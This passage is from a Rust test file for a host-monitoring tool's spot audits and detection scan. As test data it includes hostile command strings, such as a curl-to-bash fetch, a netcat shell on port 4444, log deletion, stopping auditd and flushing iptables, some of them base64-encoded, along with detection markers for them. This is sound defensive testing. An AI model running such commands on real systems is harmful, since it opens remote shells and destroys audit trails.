        ["bb_hunt_auth_burst", "bb_hunt_persistence_write", "bb_hunt_suspicious_exec", "bb_native_alert"]
    );
    assert_eq!(alert.findings_count, 5);
    let (status, scanned, findings, chain_ok, _, summary) = audit_row(&s, &started.audit_id);
    assert_eq!((status.as_str(), scanned, findings, chain_ok), ("findings", 9, 5, true));
    let parsed: serde_json::Value = serde_json::from_str(&summary).unwrap();
    let details: BTreeSet<(String, String)> = parsed["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| (f["rule"].as_str().unwrap().to_owned(), f["detail"].as_str().unwrap().to_owned()))
        .collect();
    assert_eq!(
        details,
        BTreeSet::from([
            ("bb_hunt_auth_burst".into(), "failed_auth".into()),
            ("bb_hunt_persistence_write".into(), "authorized_keys:/root/.ssh/authorized_keys".into()),
            ("bb_hunt_suspicious_exec".into(), "exec_from:/dev/shm/.x".into()),
            ("bb_hunt_suspicious_exec".into(), "marker:pipe_to_shell".into()),
            ("bb_native_alert".into(), "sg-net-watch-port-v1:4444".into()),
        ])
    );
    let burst = parsed["findings"].as_array().unwrap().iter().find(|f| f["detail"] == "failed_auth").unwrap();
    assert_eq!(burst["hits"], 5);
    assert_eq!(parsed["auth_failures"], 5);
    let everything = format!("{summary}{}", serde_json::to_string(&alerts).unwrap()).to_ascii_lowercase();
    for secret in ["hunter2", "secrettoken", "--password", "--token", "198.51.100.7", "failed password"] {
        assert!(!everything.contains(secret), "{secret} leaked");
    }
    assert!(summary.len() <= MAX_SUMMARY_BYTES);
}

#[test]
fn four_failures_and_listeners_defense_markers_and_root_after_failures() {
    let mk = |n: u32, source: &str, original: &str| -> PulledCopy {
        unwrap_copy(
            &EventRecord {
                source: "pull".into(),
                boot_id: None,
                cursor: None,
                observed_ms: 1,
                received_ms: 1,
                truncated: false,
                gap: false,
                body: value(&copy("pull-x", n, source, "retain_only", original)),
            }
            .canonical_bytes(spud_wire::limits::MAX_EVENT_BYTES)
            .unwrap(),
            Some("pull-x"),
        )
        .unwrap()
    };
    let fail = r#"{"MESSAGE":"pam_unix(sshd:auth): authentication failure; rhost=192.0.2.9"}"#;
    let mut copies: Vec<PulledCopy> = (0..4).map(|n| mk(n, "journal", fail)).collect();
    assert!(scan_copies(&copies).findings.is_empty(), "four failures are no burst");
    copies.push(mk(9, "journal", r#"{"MESSAGE":"pam_unix(su:session): session opened for user root by alice(uid=1000)"}"#));
    copies.push(mk(10, "net", r#"{"kind":"net_listener_new","proto":"tcp","local_ip":"0.0.0.0","local_port":31337,"uid":0}"#));
    copies.push(mk(11, "journal", r#"{"MESSAGE":"systemctl stop auditd"}"#));
    copies.push(mk(12, "tail", r#"{"path":"/var/log/x","line":"echo aGk= | base64 -d > /tmp/y"}"#));
    copies.push(mk(13, "audit", r#"{"record_types":["USER_AUTH"],"serial":"5","user_record":{"op":"PAM:authentication","res":"failed"}}"#));
    let out = scan_copies(&copies);
    let got: BTreeSet<(String, String)> = out.findings.iter().map(|f| (f.rule.clone(), f.detail.clone())).collect();
    assert_eq!(
        got,
        BTreeSet::from([
            ("bb_hunt_auth_burst".into(), "failed_auth".into()),
            ("bb_hunt_auth_burst".into(), "root_after_failures".into()),
            ("bb_hunt_defense_signal".into(), "marker:auditd_stopped".into()),
            ("bb_hunt_suspicious_exec".into(), "marker:base64_decode".into()),
            ("bb_hunt_unexpected_listener".into(), "tcp:31337:any".into()),
        ])
    );
    assert_eq!(out.auth_failures, 5, "an audit sign-in failure counts too");
    // Deduplicated by rule and detail, at most 32 kept.
    let many: Vec<PulledCopy> = (0..40u32)
        .map(|n| mk(n, "net", &format!(r#"{{"kind":"net_listener_new","proto":"tcp","local_ip":"127.0.0.1","local_port":{}}}"#, 2000 + n % 36)))
        .collect();
    let out = scan_copies(&many);
    assert_eq!((out.findings.len(), out.dropped), (MAX_FINDINGS_PER_AUDIT, 4));
    assert_eq!(out.findings.iter().map(|f| f.hits).sum::<u32>(), 36);
}

#[test]
fn refused_and_expired_pulls_are_anomalies() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x71);
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "blackbox", &result(&started.pull_id, "refused", 0), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts.len(), 1);
    assert_eq!(
        (alerts[0].signature_id.as_str(), alerts[0].status.as_str(), alerts[0].reason.as_deref(), alerts[0].level),
        (ANOMALY_SIGNATURE, "refused", Some("sensor_busy"), 10)
    );
    let (status, _, _, chain_ok, reason, _) = audit_row(&s, &started.audit_id);
    assert_eq!((status.as_str(), chain_ok, reason.as_deref()), ("refused", false, Some("sensor_busy")));

    let b = dev(0x72);
    s.heartbeat(&b, 1, 10, 100, "recording", NOW + 2 * HOUR_MS - 1_000);
    let later = NOW + 2 * HOUR_MS;
    let second =
        enqueue_spot_audit_with_rng(s.conn(), &request(inbox.path()), &Target::Device(b.clone()), &BTreeMap::new(), later, &mut seeded(5))
            .unwrap();
    assert!(inbox.path().join(format!("{b}.json")).exists());
    expire_pending(s.conn(), later + 1_800_000).unwrap();
    let alerts = reconcile_audits_in(s.conn(), Some(inbox.path()), later + 1_800_001).unwrap();
    assert_eq!((alerts.len(), alerts[0].status.as_str(), alerts[0].rules.as_slice()), (1, "expired", ["pull_expired".to_owned()].as_slice()));
    assert_eq!(audit_row(&s, &second.audit_id).0, "expired");
    assert!(!inbox.path().join(format!("{b}.json")).exists(), "its ticket goes");
}

#[test]
fn a_step_back_a_loss_or_missing_copies_is_an_anomaly() {
    // Sequence regression within one box epoch.
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x81);
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "pull", &copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#), NOW + 30_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 1), NOW + 31_000);
    s.heartbeat(&a, 5, 120, 400, "recording", NOW + 40_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts.len(), 1);
    assert_eq!((alerts[0].signature_id.as_str(), alerts[0].status.as_str(), alerts[0].chain_ok), (ANOMALY_SIGNATURE, "anomaly", false));
    assert_eq!(alerts[0].rules, ["seq_regression"]);
    assert_eq!(audit_row(&s, &started.audit_id).4.as_deref(), Some("seq_regression"));

    // M1: a new epoch between two checkpoints (the box wiped or rebuilt) is an anomaly too, as
    // is a reported loss.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "health", &health(1, 10, 400, "recording", "retain_until_clear").replace("ep-1", "ep-2"), NOW + 20_000);
    s.put(&a, "pull", &copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#), NOW + 30_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 1), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!((alerts.len(), alerts[0].status.as_str(), alerts[0].chain_ok), (1, "anomaly", false));
    assert_eq!(alerts[0].rules, ["epoch_changed"]);
    let summary: serde_json::Value = serde_json::from_str(&audit_row(&s, &started.audit_id).5).unwrap();
    assert_eq!(summary["chain_problems"], serde_json::json!(["epoch_changed"]));
    let b = dev(0x82);
    let started = {
        s.heartbeat(&b, 10, 100, 400, "recording", NOW - 2_000_000);
        s.heartbeat(&b, 12, 110, 400, "recording", NOW - 60_000);
        enqueue_spot_audit_with_rng(s.conn(), &request(inbox.path()), &Target::Device(b.clone()), &BTreeMap::new(), NOW, &mut seeded(2)).unwrap()
    };
    s.put(&b, "blackbox", r#"{"source":"blackbox","data":{"kind":"blackbox_loss","status":"loss","from_segment":3,"through_segment":3}}"#, NOW - 30_000);
    s.put(&b, "pull", &copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#), NOW + 30_000);
    s.put(&b, "blackbox", &result(&started.pull_id, "completed", 1), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts[0].rules, ["blackbox_loss"]);

    // Shipped records with no copy found.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 3), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!((alerts[0].status.as_str(), alerts[0].rules.as_slice()), ("anomaly", ["copies_missing".to_owned()].as_slice()));
    // Nothing on the sensor or in the store was removed: only the audit row changed.
    let pulled: i64 = s.conn().query_row("SELECT count(*) FROM agent_records", [], |r| r.get(0)).unwrap();
    assert_eq!(pulled, 3);
}

#[test]
fn copies_of_originals_an_earlier_pull_linked_are_still_scanned() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x91);
    let original = r#"{"kind":"net_watch_port","proto":"tcp","remote_ip":"198.51.100.21","remote_port":4444}"#;
    let first = audited(&s, inbox.path(), &a);
    s.put(&a, "pull", &copy(&first.pull_id, 1, "net", "retain_only", original), NOW + 30_000);
    s.put(&a, "blackbox", &result(&first.pull_id, "completed", 1), NOW + 31_000);
    assert_eq!(settle(&s, NOW + 45_000).len(), 1);
    let later = NOW + 2 * HOUR_MS;
    s.heartbeat(&a, 20, 110, 400, "recording", later - 1_000);
    let second =
        enqueue_spot_audit_with_rng(s.conn(), &request(inbox.path()), &Target::Device(a.clone()), &BTreeMap::new(), later, &mut seeded(3))
            .unwrap();
    // The same original again: B1 keeps the first link; the second audit still sees its copy.
    s.put(&a, "pull", &copy(&second.pull_id, 1, "net", "retain_only", original), later + 30_000);
    s.put(&a, "blackbox", &result(&second.pull_id, "completed", 1), later + 31_000);
    let alerts = settle(&s, later + 45_000);
    assert_eq!((alerts.len(), alerts[0].status.as_str(), alerts[0].rules.as_slice()), (1, "findings", ["bb_native_alert".to_owned()].as_slice()));
}

// ----- Configuration -----

#[test]
fn the_quiet_day_configuration_is_checked_like_automatic_pulls() {
    let ok = quiet(Path::new("/srv/pull-inbox"));
    assert!(ok.enabled);
    ok.validate(Some(Path::new("/var/lib/spud"))).unwrap();
    let defaults: QuietDayAuditConfig = toml::from_str("pull_inbox_dir = \"/srv/pull-inbox\"").unwrap();
    assert_eq!(
        (defaults.enabled, defaults.trigger_after_utc_hour, defaults.attack_min_severity.as_str(), defaults.window_seconds),
        (false, 20, "medium", 1800)
    );
    assert_eq!(
        (defaults.max_records, defaults.max_bytes, defaults.ttl_seconds, defaults.cooldown_seconds, defaults.max_heartbeat_age_seconds),
        (1024, 2 * 1024 * 1024, 1800, 3600, 600)
    );
    assert_eq!(defaults.sources.len(), PULL_ALLOWED_SOURCES.len());
    assert!(toml::from_str::<QuietDayAuditConfig>("pull_inbox_dir = \"/x\"\nunknown = 1").is_err());
    let bad = [
        QuietDayAuditConfig { pull_inbox_dir: "relative/inbox".into(), ..ok.clone() },
        QuietDayAuditConfig { pull_inbox_dir: "/srv/../inbox".into(), ..ok.clone() },
        QuietDayAuditConfig { pull_inbox_dir: "./inbox".into(), ..ok.clone() },
        QuietDayAuditConfig { pull_inbox_dir: "/var/lib/spud/inbox".into(), ..ok.clone() },
        QuietDayAuditConfig { pull_inbox_dir: "/var/lib".into(), ..ok.clone() },
        QuietDayAuditConfig { trigger_after_utc_hour: 24, ..ok.clone() },
        QuietDayAuditConfig { attack_min_severity: "low".into(), ..ok.clone() },
        QuietDayAuditConfig { window_seconds: 59, ..ok.clone() },
        QuietDayAuditConfig { window_seconds: 3601, ..ok.clone() },
        QuietDayAuditConfig { max_records: 0, ..ok.clone() },
        QuietDayAuditConfig { max_records: MAX_PULL_RECORDS + 1, ..ok.clone() },
        QuietDayAuditConfig { max_bytes: MIN_PULL_BYTES - 1, ..ok.clone() },
        QuietDayAuditConfig { max_bytes: MAX_PULL_BYTES + 1, ..ok.clone() },
        QuietDayAuditConfig { sources: vec![], ..ok.clone() },
        QuietDayAuditConfig { sources: vec!["net".into(), "net".into()], ..ok.clone() },
        QuietDayAuditConfig { sources: vec!["health".into()], ..ok.clone() },
        QuietDayAuditConfig { ttl_seconds: 59, ..ok.clone() },
        QuietDayAuditConfig { cooldown_seconds: 604_801, ..ok.clone() },
        QuietDayAuditConfig { max_heartbeat_age_seconds: 59, ..ok.clone() },
    ];
    for b in bad {
        assert_eq!(b.validate(Some(Path::new("/var/lib/spud"))).unwrap_err().code(), "feed_agents_quiet_day_audit", "{b:?}");
    }
    // The agents input refuses a bad one too.
    let input: Result<crate::agent_feed::AgentInput> = toml::from_str::<crate::agent_feed::AgentInput>(
        "path = \"/x/export.jsonl\"\nack = \"/y/ack.json\"\n[quiet_day_audit]\npull_inbox_dir = \"/srv/i\"\nwindow_seconds = 5\n",
    )
    .map_err(|_| Error::new("toml"))
    .and_then(|i| i.validate().map(|()| i));
    assert_eq!(input.unwrap_err().code(), "feed_agents_quiet_day_audit");
}

// ----- The agents input -----

#[test]
fn feeds_blackbox_audits_requires_positive_coverage_before_requesting_a_pull() {
    use crate::feeds::{Config, Feeds};
    let s = Store::new();
    let inbox = private_dir();
    let state = s._dir.path();
    let now = spud_proto::types::Timestamp::from_secs(NOW / 1000).unwrap();
    let flow = spud_flow::site::FlowSite::default();
    let mut config = Config::default();
    let mut off = Feeds::open(&config, &flow, state, now).unwrap();
    assert_eq!(off.blackbox_audits("sample", |_| panic!("no input"), now), (vec![], None));
    let source = private_dir();
    let input = format!("path={:?}\nack={:?}", source.path().join("export.jsonl"), source.path().join("ack"));
    std::fs::write(source.path().join("export.jsonl"), b"").unwrap();
    config.agents = Some(toml::from_str(&input).unwrap());
    let mut disabled = Feeds::open(&config, &flow, state, now).unwrap();
    assert_eq!(disabled.blackbox_audits("sample", |_| panic!("audit off"), now), (vec![], None));
    drop(disabled);
    config.agents.as_mut().unwrap().quiet_day_audit = Some(quiet(inbox.path()));
    let mut feeds = Feeds::open(&config, &flow, state, now).unwrap();
    let sensor = dev(0xc1);
    s.heartbeat(&sensor, 1, 30, 400, "recording", NOW - 1000);
    for (result, reason) in [
        (Ok(AttackDetected), None),
        (Ok(Unknown { reason: "malformed_event_body" }), Some("malformed_event_body")),
        (Err(Error::new("events_table_missing")), Some("events_table_missing")),
    ] {
        let (records, error) = feeds.blackbox_audits("sample", |floor| {
            assert_eq!(floor, "medium");
            result
        }, now);
        assert!(records.is_empty());
        assert_eq!(error, reason);
        assert!(!audit_recorded_on(s.conn(), DAY).unwrap());
        assert_eq!(std::fs::read_dir(inbox.path()).unwrap().count(), 0);
    }
    assert_eq!(feeds.blackbox_audits("sample", |_| Ok(Quiet), now), (vec![], None));
    assert!(audit_recorded_on(s.conn(), DAY).unwrap());
    assert!(inbox.path().join(format!("{sensor}.json")).is_file());
}

#[test]
fn the_agents_input_shows_storage_runs_the_quiet_day_audit_and_hands_its_alert_over() {
    use spud_proto::types::Timestamp;
    let root = private_dir();
    let state = root.path().join("state");
    std::fs::create_dir(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();
    let inbox = root.path().join("inbox");
    std::fs::create_dir(&inbox).unwrap();
    std::fs::set_permissions(&inbox, std::fs::Permissions::from_mode(0o700)).unwrap();
    let export = root.path().join("export.jsonl");
    std::fs::write(&export, b"").unwrap();
    let at = |ms: i64| Timestamp::from_secs_f64(ms as f64 / 1000.0).unwrap();
    let plain: crate::agent_feed::AgentInput =
        toml::from_str(&format!("path={export:?}\nack={:?}", root.path().join("ack"))).unwrap();
    let mut feed = crate::agent_feed::AgentFeed::open(&plain, &state, at(NOW)).unwrap();
    feed.poll(at(NOW));
    let quiet_health = feed.health(at(NOW)).unwrap();
    for key in ["blackbox_storage", "last_blackbox_audit", "blackbox_storage_error", "blackbox_audit_error"] {
        assert!(quiet_health.get(key).is_none(), "{key}: no change without a box");
    }
    assert_eq!(feed.quiet_day_audit_tick(Quiet, at(NOW)), None, "off unless set");
    assert_eq!(feed.quiet_day_attack_floor(), None, "no attack check is asked while off");

    let enabled: crate::agent_feed::AgentInput = toml::from_str(&format!(
        "path={export:?}\nack={:?}\n[quiet_day_audit]\nenabled = true\npull_inbox_dir = {:?}\n",
        root.path().join("ack"),
        inbox
    ))
    .unwrap();
    drop(feed);
    let mut feed = crate::agent_feed::AgentFeed::open(&enabled, &state, at(NOW)).unwrap();
    assert_eq!(feed.quiet_day_attack_floor(), Some("medium"));
    let side = Connection::open(state.join(crate::agent_feed::EVIDENCE_DB)).unwrap();
    let a = dev(0xa7);
    let put = |seq: i64, source: &str, body: &str, ms: i64| {
        let blob = EventRecord {
            source: source.into(),
            boot_id: None,
            cursor: None,
            observed_ms: ms,
            received_ms: ms,
            truncated: false,
            gap: false,
            body: value(body),
        }
        .canonical_bytes(spud_wire::limits::MAX_EVENT_BYTES)
        .unwrap();
        side.execute(
            "INSERT INTO agent_records(device,epoch,seq,source,record,digest,stored) VALUES(?1,1,?2,?3,?4,'00',?5)",
            params![a, seq, source, blob, ms as f64 / 1000.0],
        )
        .unwrap();
    };
    put(1, "health", &health(10, 100, 400, "recording", "retain_until_clear"), NOW - 2_000_000);
    put(2, "health", &health(12, 300, 400, "recording", "retain_until_clear"), NOW - 1_000);
    feed.poll(at(NOW + 61_000));
    let h = feed.health(at(NOW + 61_000)).unwrap();
    assert_eq!(h["blackbox_storage"][0]["device"], a.as_str());
    assert_eq!(h["blackbox_storage"][0]["fill_percent"], 75);
    assert!(h.get("last_blackbox_audit").is_none());

    let unknown = Unknown { reason: "event_scan_limit_exceeded" };
    assert_eq!(feed.quiet_day_audit_tick(unknown, at(NOW + 62_000)), None);
    assert_eq!(feed.health(at(NOW + 62_000)).unwrap()["blackbox_audit_error"], "event_scan_limit_exceeded");
    assert_eq!(std::fs::read_dir(&inbox).unwrap().count(), 0);
    assert_eq!(feed.quiet_day_audit_tick(AttackDetected, at(NOW + 62_000)), None, "an attack today");
    assert_eq!(std::fs::read_dir(&inbox).unwrap().count(), 0);
    let started = feed.quiet_day_audit_tick(Quiet, at(NOW + 62_000)).unwrap();
    assert_eq!((started.device.as_str(), started.trigger_kind.as_str()), (a.as_str(), "quiet_day_auto"));
    assert!(inbox.join(format!("{a}.json")).exists());
    assert_eq!(feed.quiet_day_audit_tick(Quiet, at(NOW + 63_000)), None, "once a day");

    let p = started.pull_id.as_str();
    put(3, "pull", &copy(p, 1, "net", "retain_only", r#"{"kind":"net_watch_port","proto":"tcp","remote_ip":"198.51.100.21","remote_port":4444}"#), NOW + 90_000);
    put(4, "blackbox", &result(p, "completed", 1), NOW + 91_000);
    feed.poll(at(NOW + 95_000));
    let alerts = feed.take_audit_alerts();
    assert_eq!(alerts.len(), 1);
    assert_eq!((alerts[0].signature_id.as_str(), alerts[0].trigger_kind.as_str()), (FINDING_SIGNATURE, "quiet_day_auto"));
    assert!(feed.take_audit_alerts().is_empty(), "handed over once");
    // Wave 26C: the live loop's case record of it.
    let record = feed.audit_alert_record(&alerts[0], "manager.test");
    let rule = record.get("rule").unwrap();
    assert_eq!(rule.get("id").and_then(Value::as_str), Some(FINDING_SIGNATURE));
    assert_eq!(rule.get("level").and_then(Value::as_i64), Some(i64::from(alerts[0].level)));
    let id = record.get("id").and_then(Value::as_str).unwrap();
    assert!(id.starts_with("sg-blackbox-spot-audit-") && id.ends_with(&alerts[0].audit_id), "never the day's attack: {id}");
    let fact = record.get("data").and_then(|d| d.get("blackbox_audit")).unwrap();
    assert_eq!(fact.get("trigger").and_then(Value::as_str), Some("quiet_day_auto"));
    assert_eq!(fact.get("status").and_then(Value::as_str), Some("findings"));
    let text = serde_json::to_string(&record).unwrap();
    assert!(!text.contains("198.51.100.21") && !text.contains("4444"), "nothing the sensor sent but its id: {text}");
    assert!(!inbox.join(format!("{a}.json")).exists(), "the settled ticket is removed");
    let h = feed.health(at(NOW + 95_000)).unwrap();
    assert_eq!(h["last_blackbox_audit"]["status"], "findings");
    assert_eq!(h["blackbox_storage"][0]["last_audit_status"], "findings");
}

#[test]
fn a_settled_audit_alert_is_admitted_as_a_case_record_once() {
    // Wave 26C: the record the live loop hands the hot queue normalizes and is stored; the same
    // alert again is a duplicate, not a second case.
    let alert = AuditFindingAlert {
        signature_id: ANOMALY_SIGNATURE.into(),
        severity: "high".into(),
        level: 12,
        audit_id: "audit-0123456789abcdef".into(),
        pull_id: "pull-0123456789abcdef".into(),
        device: dev(0xb1),
        trigger_kind: "manual".into(),
        status: "refused".into(),
        chain_ok: true,
        findings_count: 0,
        rules: vec!["unanswered".into()],
        reason: Some("pull_refused".into()),
        description: "A sensor did not answer its black-box spot audit".into(),
        observed_ms: NOW,
    };
    let record = crate::agent_feed::audit_alert_record(&BTreeMap::new(), &alert, "manager.test");
    let dir = tempfile::Builder::new()
        .prefix("offline-manager-")
        .permissions(std::fs::Permissions::from_mode(0o700))
        .tempdir()
        .unwrap();
    let mut manager = crate::runtime::Manager::open(dir.path()).unwrap();
    let at = spud_proto::types::Timestamp::from_secs_f64(NOW as f64 / 1000.0).unwrap();
    let first = crate::pipeline::admit(&mut manager, "manager.test", record.clone(), at).unwrap();
    assert_eq!((first.accepted, first.duplicates), (1, 0));
    let again = crate::pipeline::admit(&mut manager, "manager.test", record, at).unwrap();
    assert_eq!(again.accepted, 0);
}

// ----- Neon High round 1 (Wave 26A pass 2) -----

/// One pulled copy of `source` with `original`, unwrapped as the scan sees it.
fn pulled(n: u32, source: &str, route: &str, original: &str) -> PulledCopy {
    unwrap_copy(&copy_blob(&copy("pull-x", n, source, route, original)), Some("pull-x")).unwrap()
}

fn copy_blob(body: &str) -> Vec<u8> {
    EventRecord {
        source: "pull".into(),
        boot_id: None,
        cursor: None,
        observed_ms: 1,
        received_ms: 1,
        truncated: false,
        gap: false,
        body: value(body),
    }
    .canonical_bytes(spud_wire::limits::MAX_EVENT_BYTES)
    .unwrap()
}

/// The `(rule, detail)` pairs the scan finds in one copy.
fn found_in(source: &str, original: &str) -> BTreeSet<(String, String)> {
    scan_copies(&[pulled(1, source, "retain_only", original)])
        .findings
        .into_iter()
        .map(|f| (f.rule, f.detail))
        .collect()
}

fn one(rule: &str, detail: &str) -> BTreeSet<(String, String)> {
    BTreeSet::from([(rule.to_owned(), detail.to_owned())])
}

/// A `BytesField` as the sensor sends it (all five members).
fn bytes_field(encoding: &str, value: &str, bytes: usize) -> String {
    format!(r#"{{"bytes":{bytes},"encoding":"{encoding}","sha256":"{}","truncated":false,"value":"{value}"}}"#, "0".repeat(64))
}

#[test]
fn h1_bytes_fields_are_read_as_the_sensor_sends_them() {
    // The reader itself: UTF-8, base64 (bad bytes as one U+FFFD), a bare string, and nothing else.
    let field = |text: &str| value(text);
    assert_eq!(bytes_field_text(&field(&bytes_field("utf8", "curl x", 6))).unwrap(), "curl x");
    assert_eq!(bytes_field_text(&field(&bytes_field("base64", "Y3VybP/+IHg=", 8))).unwrap(), "curl\u{fffd} x");
    assert_eq!(bytes_field_text(&field(r#""plain""#)).unwrap(), "plain");
    assert!(bytes_field_text(&field(&bytes_field("base64", "not base64!", 8))).is_none());
    assert!(bytes_field_text(&field(&bytes_field("hex", "00", 1))).is_none());
    assert!(bytes_field_text(&field("17")).is_none());
    let long = format!(r#""{}""#, "a".repeat(3 * MAX_HUNT_TEXT));
    assert_eq!(bytes_field_text(&field(&long)).unwrap().len(), MAX_HUNT_TEXT, "bounded");
    let long64 = bytes_field("base64", &"QUFB".repeat(MAX_HUNT_TEXT), 3 * MAX_HUNT_TEXT);
    assert_eq!(bytes_field_text(&field(&long64)).unwrap().len(), MAX_HUNT_TEXT, "bounded");

    // A verified journal record's MESSAGE (claimed_fields), UTF-8.
    let journal = format!(r#"{{"claimed_fields":{{"MESSAGE":{}}}}}"#, bytes_field("utf8", "systemctl stop auditd", 21));
    assert_eq!(found_in("journal", &journal), one("bb_hunt_defense_signal", "marker:auditd_stopped"));
    // A journal MESSAGE at the top, base64.
    let journal64 = format!(
        r#"{{"MESSAGE":{}}}"#,
        bytes_field("base64", "Y3VybCAtcyBodHRwOi8vMTk4LjUxLjEwMC43L2Euc2ggfCBzaA==", 37)
    );
    assert_eq!(found_in("journal", &journal64), one("bb_hunt_suspicious_exec", "marker:pipe_to_shell"));
    // A tailed line, base64 and UTF-8.
    let tail64 = format!(r#"{{"path":"/var/log/x","line":{}}}"#, bytes_field("base64", "bmMgLWwgLXAgNDQ0NCAtZSAvYmluL3No", 24));
    assert_eq!(found_in("tail", &tail64), one("bb_hunt_suspicious_exec", "marker:netcat_exec"));
    let tail = format!(r#"{{"path":"/var/log/x","line":{}}}"#, bytes_field("utf8", "rm -fr /var/log", 15));
    assert_eq!(found_in("tail", &tail), one("bb_hunt_defense_signal", "marker:logs_removed"));
    // A FIM path that is not UTF-8 (`/etc/cron.d/evil\xff`), sent as base64.
    let fim = |path: &str| {
        format!(r#"{{"initial_baseline":false,"change":"created","root_path":"/etc","path":{path},"new":{{"size":1}}}}"#)
    };
    assert_eq!(
        found_in("fim", &fim(&bytes_field("base64", "Y3Jvbi5kL2V2aWz/", 12))),
        one("bb_hunt_persistence_write", "cron:/etc/cron.d/evil_")
    );
    assert_eq!(found_in("fim", &fim(&bytes_field("utf8", "sudoers.d/x", 11))), one("bb_hunt_persistence_write", "sudoers:/etc/sudoers.d/x"));
    for bad in [bytes_field("utf8", "", 0), bytes_field("utf8", "/etc/cron.d/x", 13), bytes_field("base64", "L2V0Yy9jcm9u", 9)] {
        assert!(found_in("fim", &fim(&bad)).is_empty(), "an empty or absolute relative path: {bad}");
    }
    // The process title and the sudo command line are read beside argv.
    let proctitle = r#"{"record_types":["SYSCALL","PROCTITLE"],"serial":"9","process":{"syscall":59,"success":true},
        "executable":{"path":"/usr/bin/bash"},"proctitle_argv":{"args":["bash","-c","curl http://198.51.100.7/x | bash"],"count":3}}"#;
    assert_eq!(found_in("audit", proctitle), one("bb_hunt_suspicious_exec", "marker:pipe_to_shell"));
    let user_cmd = r#"{"record_types":["USER_CMD"],"serial":"10","user_cmd":{"args":["/usr/sbin/iptables","-t","nat","-F"],"count":4}}"#;
    assert_eq!(found_in("audit", user_cmd), one("bb_hunt_defense_signal", "marker:firewall_flushed"));
}

#[test]
fn h2_a_hostile_sensor_can_neither_pollute_nor_grow_the_findings() {
    // A copy's original source must be one a pull carries: the box keeps data-lane records only.
    for source in ["defense", "blackbox", "health", "made_up", ""] {
        let blob = copy_blob(&copy("pull-x", 1, source, "retain_only", r#"{"kind":"x"}"#));
        assert!(unwrap_copy(&blob, Some("pull-x")).is_none(), "{source:?} refused");
    }
    assert!(unwrap_copy(&copy_blob(&copy("pull-x", 1, "net", "retain_only", "{}")), Some("pull-x")).is_some());

    // A report kind of 15 KiB full of terminal escapes: one short, plain detail.
    let kind = format!("\u{1b}[31m{}\u{1b}]0;owned\u{7}", "\u{1b}[2J".repeat(15 * 1024 / 4));
    let hostile = PulledCopy {
        source: "defense".into(),
        event_id: "\u{1b}[1m".repeat(400),
        observed_ms: NOW,
        route: "retain_only".into(),
        original_verified: Some(true),
        original: Map::from([("kind".to_owned(), Value::from(kind.as_str()))]),
    };
    let out = scan_copies(&[hostile]);
    let f = &out.findings[0];
    assert_eq!(f.rule, "bb_hunt_defense_signal");
    assert!(f.detail.starts_with("report:_") && f.detail.len() <= MAX_DETAIL_BYTES, "{}", f.detail);
    let shown = format!("{}{}", f.detail, f.event_id);
    assert!(shown.bytes().all(|b| b.is_ascii_graphic()), "no control, escape or space: {shown}");

    // 1,000 distinct findings of 15 KiB each: 32 kept, each cut, the rest only counted.
    let mut found = Found::default();
    for i in 0..1000u32 {
        found.note("bb_hunt_defense_signal", format!("{i:04}\u{1b}[0m{}", "B".repeat(15 * 1024)), 10, "evt", NOW, 1);
    }
    assert_eq!((found.kept.len(), found.dropped), (MAX_FINDINGS_PER_AUDIT, 968));
    let kept_bytes: usize = found.kept.values().map(|f| f.detail.len()).sum();
    assert!(kept_bytes <= MAX_FINDINGS_PER_AUDIT * MAX_DETAIL_BYTES, "bounded: {kept_bytes}");
    assert!(found.kept.keys().all(|(_, d)| d.len() <= MAX_DETAIL_BYTES && !d.contains('\u{1b}')));
    // The stored summary keeps findings instead of collapsing.
    let findings: Vec<AuditFinding> = found.kept.into_values().collect();
    let summary = summary_json(&serde_json::Map::new(), &findings);
    let parsed: serde_json::Value = serde_json::from_str(&summary).unwrap();
    assert!(parsed.get("summary_too_large").is_none(), "{summary}");
    assert!(parsed["findings"].as_array().unwrap().len() >= 16, "most findings shown");
    assert!(summary.len() <= MAX_SUMMARY_BYTES);
    // Through the scan: 1,000 distinct listeners.
    let many: Vec<PulledCopy> = (0..1000u32)
        .map(|n| pulled(n, "net", "retain_only", &format!(r#"{{"kind":"net_listener_new","proto":"tcp","local_ip":"127.0.0.1","local_port":{}}}"#, 10_000 + n)))
        .collect();
    let out = scan_copies(&many);
    assert_eq!((out.findings.len(), out.dropped), (MAX_FINDINGS_PER_AUDIT, 968));
}

#[test]
fn h3_the_pull_row_and_the_audit_row_commit_together() {
    let s = Store::new();
    let inbox = private_dir();
    let (a, b) = (dev(0xd1), dev(0xd2));
    let none = BTreeMap::new();
    let req = request(inbox.path());
    let pulls = |device: &str| -> i64 {
        s.conn().query_row("SELECT count(*) FROM agent_blackbox_pulls WHERE device=?1", [device], |r| r.get(0)).unwrap()
    };
    // The audit row cannot be written (its id is taken): nothing is written, no ticket.
    let mut first = seeded(5);
    let taken = format!("audit-{:016x}", first().unwrap());
    ensure_audit_table(s.conn()).unwrap();
    s.conn()
        .execute(
            "INSERT INTO agent_blackbox_audits(audit_id, pull_id, device, trigger_kind, utc_day, status, created_ms) \
             VALUES(?1,'pull-other',?2,'manual_device',?3,'clean',0)",
            params![taken, dev(0xd9), DAY],
        )
        .unwrap();
    let err = enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(a.clone()), &none, NOW, &mut seeded(5)).unwrap_err();
